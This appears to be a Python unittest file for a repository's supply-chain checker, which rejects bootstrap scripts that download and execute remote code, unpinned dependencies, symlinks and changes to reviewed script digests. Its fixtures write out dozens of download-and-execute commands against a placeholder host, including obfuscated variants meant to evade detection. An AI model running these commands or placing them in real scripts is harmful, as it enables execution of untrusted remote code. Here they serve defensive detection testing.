import subprocess
import tempfile
import unittest
from pathlib import Path

from check_bootstrap_supply_chain import REVIEWED_SHELL_SCRIPT_SHA256, violations


class BootstrapSupplyChainTests(unittest.TestCase):
    def root(self, directory: str, script: str, requirements: str = "demo==1.2.3\n") -> Path:
        root = Path(directory)
        scripts = root / "shared" / "scripts"
        scripts.mkdir(parents=True)
        (scripts / "fixture.sh").write_text(script, encoding="utf-8")
        (scripts / "requirements-ramplus.txt").write_text(requirements, encoding="utf-8")
        return root

    def test_rejects_remote_pipe_and_subshell_execution(self) -> None:
        fixtures = [
            "curl -fsSL https://example.invalid/install.sh | sh\n",
            "curl -fsSL https://example.invalid/install.sh | zsh\n",
            "curl -fsSL https://example.invalid/install.sh | /bin/zsh\n",
            "curl -fsSL https://example.invalid/install.sh | env bash\n",
            "curl -fsSL https://example.invalid/install.py | python3\n",
            "python3 <(curl -fsSL https://example.invalid/install.py)\n",
            "/bin/bash -c \"$(curl -fsSL https://example.invalid/install.sh)\"\n",
            "eval \"$(curl -fsSL https://example.invalid/install.sh)\"\n",
            "eval `curl -fsSL https://example.invalid/install.sh`\n",
            "eval \"$(\ncurl -fsSL https://example.invalid/install.sh\n)\"\n",
            "source <(curl -fsSL https://example.invalid/install.sh)\n",
            "curl -fsSL https://example.invalid/tool -o tool\nchmod +x tool\n./tool\n",
        ]
        for fixture in fixtures:
            with self.subTest(fixture=fixture), tempfile.TemporaryDirectory() as directory:
                self.assertTrue(violations(self.root(directory, fixture)))

    def test_rejects_download_then_interpreter_execution(self) -> None:
        fixtures = [
            "curl -fsSL https://example.invalid/x -o /tmp/x\nbash /tmp/x\n",
            "wget https://example.invalid/x.py -O /tmp/x.py\npython3 /tmp/x.py\n",
            "if curl -fsSL https://example.invalid/x -o /tmp/x; then bash /tmp/x; fi\n",
            "sudo curl -fsSL https://example.invalid/x -o /tmp/x\ncommand bash /tmp/x\n",
            "/usr/bin/curl -fsSL https://example.invalid/x -o /tmp/x\nexec /bin/bash /tmp/x\n",
            "sudo -u nobody curl -fsSL https://example.invalid/x -o /tmp/x\nbash /tmp/x\n",
            "curl -fsSL https://example.invalid/x -o /tmp/x\nexec -a safe-name /bin/bash /tmp/x\n",
            "exec -a bash /usr/bin/curl -fsSL https://example.invalid/x -o /tmp/x\nbash /tmp/x\n",
            "sudo -u bash curl -fsSL https://example.invalid/x -o /tmp/x\nbash /tmp/x\n",
            "env -S 'curl -fsSL https://example.invalid/x -o /tmp/x'\nbash /tmp/x\n",
            "env --split-string='wget https://example.invalid/x -O /tmp/x'\nbash /tmp/x\n",
            "env -S'curl -fsSL https://example.invalid/x -o /tmp/x'\nbash /tmp/x\n",
        ]
        for fixture in fixtures:
            with self.subTest(fixture=fixture), tempfile.TemporaryDirectory() as directory:
                root = self.root(directory, fixture)
                self.assertTrue(any("artifact-bound" in failure for failure in violations(root)))

    def test_rejects_download_then_source_eval_or_nested_shell(self) -> None:
        fixtures = [
            "curl -fsSL https://example.invalid/x -o /tmp/x\n. /tmp/x\n",
            "wget https://example.invalid/x -O /tmp/x\nsource /tmp/x\n",
            "curl -fsSL https://example.invalid/x -o /tmp/x\neval \"$(cat /tmp/x)\"\n",
            "curl -fsSL https://example.invalid/x -o /tmp/x\nbash -c 'source /tmp/x'\n",
            "curl -fsSL https://example.invalid/x -o /tmp/x\npython3 -c 'exec(open(\"/tmp/x\").read())'\n",
            "sh -c 'curl -fsSL https://example.invalid/x -o /tmp/x; . /tmp/x'\n",
            "command sh -c 'curl -fsSL https://example.invalid/x -o /tmp/x; . /tmp/x'\n",
            "bash -ec 'curl -fsSL https://example.invalid/x -o /tmp/x; . /tmp/x'\n",
            "curl -fsSL https://example.invalid/x -o /tmp/x\nprintf /tmp/x | xargs bash\n",
            "curl -fsSL https://example.invalid/x -o /tmp/x\nfind /tmp -name x -exec bash {} \\;\n",
        ]
        for fixture in fixtures:
            with self.subTest(fixture=fixture), tempfile.TemporaryDirectory() as directory:
                failures = violations(self.root(directory, fixture))
                self.assertTrue(any("artifact-bound" in failure for failure in failures))

    def test_rejects_constant_indirection_continuations_and_numeric_chmod(self) -> None:
        fixtures = [
            "GET=curl\n$GET -fsSL https://example.invalid/x -o /tmp/x\nbash /tmp/x\n",
            "GET=curl; $GET -fsSL https://example.invalid/x -o /tmp/x\nbash /tmp/x\n",
            "${GET:-curl} -fsSL https://example.invalid/x -o /tmp/x\nbash /tmp/x\n",
            "RUN=bash\ncurl -fsSL https://example.invalid/x -o /tmp/x\n$RUN /tmp/x\n",
            "RUN=source; curl -fsSL https://example.invalid/x -o /tmp/x; $RUN /tmp/x\n",
            "timeout 30 curl -fsSL https://example.invalid/x -o /tmp/x\nbash /tmp/x\n",
            "curl -fsSL https://example.invalid/x -o /tmp/x\npython3 -c'exec(open(\"/tmp/x\").read())'\n",
            "cu\\\nrl -fsSL https://example.invalid/x -o /tmp/x\nso\\\nurce /tmp/x\n",
            "curl -fsSL https://example.invalid/x -o /tmp/x\nchmod 755 /tmp/x\n/tmp/x\n",
            "curl -fsSL https://example.invalid/x -o /tmp/x\nMODE=755\nchmod \"$MODE\" /tmp/x\nPATH=/tmp:$PATH x\n",
            "cp /bin/true /tmp/x\ncurl -fsSL https://example.invalid/x -o /tmp/x\nPATH=/tmp:$PATH x\n",
            "cp /bin/true /tmp/x\ncurl -fsSL https://example.invalid/x -o /tmp/x\nprintf /tmp/x | xargs /tmp/x\n",
            "cp /bin/true /tmp/x\ncurl -fsSL https://example.invalid/x -o /tmp/x\nfind /tmp -name x -exec {} \\;\n",
            "shopt -s expand_aliases\nalias get='curl'\nget -fsSL https://example.invalid/x -o /tmp/x\nbash /tmp/x\n",
        ]
        for fixture in fixtures:
            with self.subTest(fixture=fixture), tempfile.TemporaryDirectory() as directory:
                failures = violations(self.root(directory, fixture))
                self.assertTrue(any("artifact-bound" in failure for failure in failures))

    def test_downloader_text_requires_a_reviewed_whole_script_digest(self) -> None:
        fixtures = [
            "curl -fsSL https://example.invalid/archive.tgz -o archive.tgz\npython3 -c 'print(\"local only\")'\n",
            "curl -fsSL https://example.invalid/archive.tgz -o archive.tgz; printf ok | cat\n",
            "printf '%s\\n' 'curl https://example.invalid/install | sh'\n",
        ]
        for fixture in fixtures:
            with self.subTest(fixture=fixture), tempfile.TemporaryDirectory() as directory:
                self.assertTrue(any("artifact-bound reviewed digest" in failure
                                    for failure in violations(self.root(directory, fixture))))

    def test_unrelated_hash_check_does_not_authorize_downloaded_executable(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = self.root(
                directory,
                "printf '%s  %s\\n' \"$SAFE_SHA\" safe | sha256sum --check\n"
                "curl -fsSL https://example.invalid/tool -o tool\n"
                "chmod +x tool\n./tool\n",
            )
            self.assertTrue(any("artifact-bound" in failure for failure in violations(root)))

    def test_rejects_known_mutable_installers_and_unpinned_git(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = self.root(
                directory,
                "echo https://sh.rustup.rs\n"
                "python -m pip install git+https://github.com/example/project.git\n",
            )
            failures = violations(root)
            self.assertTrue(any("mutable remote installer" in failure for failure in failures))
            self.assertTrue(any("unpinned git requirement" in failure for failure in failures))

    def test_rejects_unpinned_direct_requirement(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = self.root(directory, "echo safe\n", "demo\n")
            self.assertTrue(any("not exactly pinned" in failure for failure in violations(root)))

    def test_repository_setup_enforces_pinned_rust_floor(self) -> None:
        root = Path(__file__).resolve().parents[2]
        setup = (root / "shared" / "scripts" / "setup-dev.sh").read_text(encoding="utf-8")
        toolchain = (root / "rust-toolchain.toml").read_text(encoding="utf-8")
        self.assertIn('channel = "1.100"', toolchain)
        self.assertIn("RUST_MAJOR == 1 && RUST_MINOR < 100", setup)

    def test_appimage_allowlist_rejects_second_downloaded_executable(self) -> None:
        repository = Path(__file__).resolve().parents[2]
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            destination = root / "packaging" / "appimage"
            destination.mkdir(parents=True)
            original = (repository / "packaging/appimage/build-appimage.sh").read_text(encoding="utf-8")
            (destination / "build-appimage.sh").write_text(
                original + "\ncommand curl -o evil https://example.invalid/evil\nbash evil\n",
                encoding="utf-8",
            )
            scripts = root / "shared" / "scripts"
            scripts.mkdir(parents=True)
            (scripts / "requirements-ramplus.txt").write_text("demo==1.0\n", encoding="utf-8")
            self.assertTrue(any("artifact-bound" in failure for failure in violations(root)))

    def test_appimage_allowlist_digest_is_unconditional(self) -> None:
        repository = Path(__file__).resolve().parents[2]
        original = (repository / "packaging/appimage/build-appimage.sh").read_text(encoding="utf-8")
        replacements = [
            "GET=curl\n$GET -o /tmp/x https://example.invalid/x\n. /tmp/x\n",
            "cu\\\nrl -o /tmp/x https://example.invalid/x\nsource /tmp/x\n",
            original + "\n# one-byte contract drift\n",
        ]
        for replacement in replacements:
            with self.subTest(replacement=replacement[:40]), tempfile.TemporaryDirectory() as directory:
                root = Path(directory)
                appimage = root / "packaging/appimage"
                appimage.mkdir(parents=True)
                (appimage / "build-appimage.sh").write_text(replacement, encoding="utf-8")
                scripts = root / "shared/scripts"
                scripts.mkdir(parents=True)
                (scripts / "requirements-ramplus.txt").write_text("demo==1.0\n", encoding="utf-8")
                failures = violations(root)
                self.assertTrue(any("artifact-bound shell script digest changed" in failure
                                    for failure in failures))

    def test_git_discovery_covers_shell_names_and_ignores_build_outputs(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            subprocess.run(["git", "init", "-q", str(root)], check=True)
            scripts = root / "shared/scripts"
            scripts.mkdir(parents=True)
            (scripts / "requirements-ramplus.txt").write_text("demo==1.0\n", encoding="utf-8")
            (root / "safe.sh").write_text("#!/bin/sh\necho safe\n", encoding="utf-8")
            malicious = [root / "bootstrap.bash", root / "bootstrap", root / "bøotstrap.sh"]
            for path in malicious:
                shebang = "#!/usr/bin/env -S -i /bin/bash -eu" if path.name == "bootstrap" else "#!/bin/bash"
                path.write_text(
                    f"{shebang}\ncurl -fsSL https://example.invalid/x -o /tmp/x\nsource /tmp/x\n",
                    encoding="utf-8",
                )
            newline_path = root / "line\nbreak.sh"
            newline_created = True
            try:
                newline_path.write_text(
                    "#!/bin/sh\ncurl -fsSL https://example.invalid/x -o /tmp/x\n. /tmp/x\n",
                    encoding="utf-8",
                )
            except OSError:
                newline_created = False
            (root / ".gitignore").write_text("build/\n", encoding="utf-8")
            ignored = root / "build/generated.sh"
            ignored.parent.mkdir()
            ignored.write_text("curl https://example.invalid/x | sh\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(root), "add", "-A"], check=True)
            failures = violations(root)
            for path in malicious:
                self.assertTrue(any(failure.startswith(f"{path.name}:") for failure in failures))
            if newline_created:
                self.assertTrue(any(failure.startswith("line\nbreak.sh:") for failure in failures))
            self.assertFalse(any("build" in failure and "generated.sh" in failure for failure in failures))

    def test_rejects_package_build_and_attached_env_shell_forms(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            subprocess.run(["git", "init", "-q", str(root)], check=True)
            scripts = root / "shared/scripts"
            scripts.mkdir(parents=True)
            (scripts / "requirements-ramplus.txt").write_text("demo==1.0\n", encoding="utf-8")
            package = root / "packaging/aur/PKGBUILD"
            package.parent.mkdir(parents=True)
            package.write_text("prepare() { curl https://example.invalid/x | bash; }\n", encoding="utf-8")
            attached = root / "attached"
            attached.write_text("#!/usr/bin/env -Sbash -eu\necho unsafe\n", encoding="utf-8")
            split = root / "split"
            split.write_text("#!/usr/bin/env --split-string=bash -eu\necho unsafe\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(root), "add", "-A"], check=True)
            failures = violations(root)
            for relative in ("packaging\\aur\\PKGBUILD", "attached", "split"):
                self.assertTrue(any(failure.replace("/", "\\").startswith(f"{relative}:")
                                    for failure in failures))

    def test_rejects_tracked_symlink_and_overlong_extensionless_shebang(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            subprocess.run(["git", "init", "-q", str(root)], check=True)
            scripts = root / "shared/scripts"
            scripts.mkdir(parents=True)
            (scripts / "requirements-ramplus.txt").write_text("demo==1.0\n", encoding="utf-8")
            long_script = root / "bootstrap"
            long_script.write_text(
                "#!/usr/bin/env -S " + ("-u SAFE " * 600) + "bash -eu\n"
                "curl https://example.invalid/x | bash\n",
                encoding="utf-8",
            )
            blob = subprocess.run(
                ["git", "-C", str(root), "hash-object", "-w", "--stdin"],
                input=b"generated/payload",
                check=True,
                capture_output=True,
            ).stdout.decode("ascii").strip()
            subprocess.run(
                ["git", "-C", str(root), "update-index", "--add", "--cacheinfo", f"120000,{blob},dangling.sh"],
                check=True,
            )
            repository = Path(__file__).resolve().parents[2]
            build = root / "build.sh"
            build.write_text((repository / "build.sh").read_text(encoding="utf-8"), encoding="utf-8")
            subprocess.run(["git", "-C", str(root), "add", "build.sh"], check=True)
            subprocess.run(
                ["git", "-C", str(root), "update-index", "--cacheinfo", f"120000,{blob},build.sh"],
                check=True,
            )
            subprocess.run(["git", "-C", str(root), "add", "bootstrap", "shared/scripts/requirements-ramplus.txt"], check=True)
            failures = violations(root)
            self.assertTrue(any(failure.startswith("dangling.sh:") and "symlinks are forbidden" in failure
                                for failure in failures))
            self.assertTrue(any(failure.startswith("build.sh:") and "symlinks are forbidden" in failure
                                for failure in failures))
            self.assertTrue(any(failure.startswith("bootstrap:") and "reviewed digest" in failure
                                for failure in failures))

    def test_empty_tracked_shell_set_is_valid(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            subprocess.run(["git", "init", "-q", str(root)], check=True)
            scripts = root / "shared/scripts"
            scripts.mkdir(parents=True)
            requirements = scripts / "requirements-ramplus.txt"
            requirements.write_text("demo==1.0\n", encoding="utf-8")
            (root / ".gitignore").write_text("build/\n", encoding="utf-8")
            ignored = root / "build/generated.sh"
            ignored.parent.mkdir()
            ignored.write_text("curl https://example.invalid/x | sh\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(root), "add", ".gitignore", "shared/scripts/requirements-ramplus.txt"], check=True)
            self.assertEqual(violations(root), [])

    def test_reviewed_shell_script_inventory_is_exact(self) -> None:
        self.assertEqual(REVIEWED_SHELL_SCRIPT_SHA256, {
            "platforms/linux/src/app/tests/native_launch_smoke.sh": "6350484466b32dd622e79ca01a4fb1dfa2f3ab0fb8b26cb4031eda00e5415d55",
            "build.sh": "0bccb6ce7c8c0c65e75a95ce112d967f7a31fe1f1e911d208d992f45bda0b203",
            "packaging/appimage/build-appimage.sh": "63eb6aebfb4a26be3e3def3c00ca958e7de7afb7b61a0d461955096076791bc5",
            "packaging/aur/PKGBUILD": "3dd59c48bdb7d08347c2b8ed2c0ad0f8d36c56abdb0b8a327db56ff4eb1b1c89",
            "platforms/apple/run.sh": "42c5f7aa4f0a73eb37fd2616bb746f724b2b6416a65423ee11cc0d6d921dcf6f",
            "platforms/apple/scripts/assemble_app.sh": "6e59bbbe083c0b8bd033f2452dfe90163a22b069124c2724a40993f7e9ef775f",
            "platforms/apple/scripts/build_corpus.sh": "a5f53f4df77c07dc7aefd4e0c31dbbaa90dac92e68d3e614c789c36320cced87",
            "platforms/apple/scripts/build_dmg.sh": "f94530031b064c8619eba0ee19bfaf5435876ed0913fe0b5fedb63022fa73a7d",
            "platforms/apple/scripts/ensure_mlx_metallib.sh": "397a395600117b92b4a12dcbb9bb8a59b1fe0fe666bf727f6186ae6d4f68c15f",
            "platforms/apple/scripts/iterate.sh": "d1a8b267f80e4ef1f1ecaa52c32ad9f4a1d906998edfa323cc2c306a68bfa3dc",
            "platforms/apple/scripts/testflight.sh": "0a6b73aa896f6eb225f5c0f7947631d55d99e35d632b05d32140c018ce5a2b9f",
            "platforms/apple/scripts/release.sh": "8a288efe4be4d476f2cc8ac74f8183e31dd097b7e0f813ea55fe70439c0c150c",
            "platforms/apple/scripts/wipe_local_state.sh": "2e5cc7bc43084c64c53bc8e415fd0ccf9beab6207e93126d55fdf6689aada6df",
            "platforms/linux/build/build.sh": "89d1c90515d648a77d76e710a2c2c70e069ad0e57fb1e90dcd83ef31484ee95f",
            "platforms/linux/build/build-llama-runtime.sh": "854af3a16a1fd12df48199e79bb0d6989d644aeb987c09540ed110e710e6efef",
            "scripts/build-tools.sh": "7b05b7e816d057251d3a4239c55633c394899662c0383b747c89c35b0733cb3e",
            "shared/scripts/check_tls_pins.sh": "3096b3be8c3e93030cb5c69c1157c76413e51a333c785e70392feaf46c527024",
            "shared/scripts/build_ffmpeg_lgpl_linux.sh": "18b235201c4fa3740f7c31b8bd429558520d6084a57b0a7f94beb880098be7db",
            "shared/scripts/build_ffmpeg_lgpl_windows_x64.sh": "9f1a958f27fcf20ec3ff762ca84528e0b4fcda1f88f81ccb988bf36ea3f10d46",
            "shared/scripts/run_local_audit_gate.sh": "96f0d2d77eddece17aba99229b92d7385d2c06bbead05f275b890e3eec99a2a7",
            "shared/scripts/strip-release.sh": "f9d4c13a647780e01f3aa49fe6bd24ad79ba47178440c1a1d71746ed3e67cdf4",
            "shared/scripts/remap-paths.sh": "f5a3fc36f01fa28e13fe49dea71a890fd468dfdf59121d8f571c9839d1e434f8",
            "shared/scripts/setup-dev.sh": "5fa3252925e49c65913760de7ac25b48734a4c35b23718f91d9702f6ccdfeb85",
            "tools/git-hooks/pre-commit": "30ce0c4982fb3b163e84948dd3c84f268761e03ace1428346f21f79b59e9da5b",
        })

    def test_repository_reviewed_download_exec_contract_passes(self) -> None:
        root = Path(__file__).resolve().parents[2]
        self.assertEqual(violations(root), [])

    def test_new_download_only_script_still_requires_explicit_review(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = self.root(
                directory,
                "curl -fsSL https://example.invalid/archive.tar.gz -o archive.tar.gz\n"
                "python -m pip install git+https://github.com/example/project.git@0123456789abcdef0123456789abcdef01234567\n",
                "demo==1.2.3\nother-package==4.5.6\n",
            )
            self.assertTrue(any("artifact-bound reviewed digest" in failure
                                for failure in violations(root)))


if __name__ == "__main__":
    unittest.main()
